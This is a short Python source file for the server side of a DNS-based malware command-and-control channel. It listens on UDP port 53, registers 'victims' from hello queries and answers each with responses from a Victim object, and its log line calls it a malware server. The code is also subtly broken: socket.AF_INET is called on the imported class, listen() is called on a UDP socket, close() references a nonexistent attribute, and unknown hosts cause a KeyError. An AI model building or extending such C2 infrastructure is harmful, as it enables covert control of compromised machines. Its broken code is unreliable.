from objects.Victim import Victim
from objects.DNSQuery import DNSQuery
from socket import socket
import logging


class QueriesManager:

    victims: dict[str, Victim]
    s: socket
    max_paquet_size: int = 65527
    max_victims_number: int = 50

    def __init__(self) -> None:
        self.victims = {}

    def start(
        self, listening_host: str = "localhost", listening_port: int = 53
    ) -> None:
        logging.basicConfig(level=logging.INFO)
        logging.info(
            f"Sarting malware server on {listening_host} {listening_port} (UDP)."
        )
        self.s = socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.s.bind((listening_host, listening_port))
        self.s.listen(QueriesManager.max_victims_number)
        while True:
            data, (host, port) = self.s.recvfrom(QueriesManager.max_paquet_size)
            dnsquery = DNSQuery(data)
            if dnsquery.isHelloQuery():
                self.victims[host] = Victim(host, port)
            response = self.victims[host].getResponse(dnsquery)
            self.s.sendto(response, (host, port))

    def close(self) -> None:
        self.socket.close()
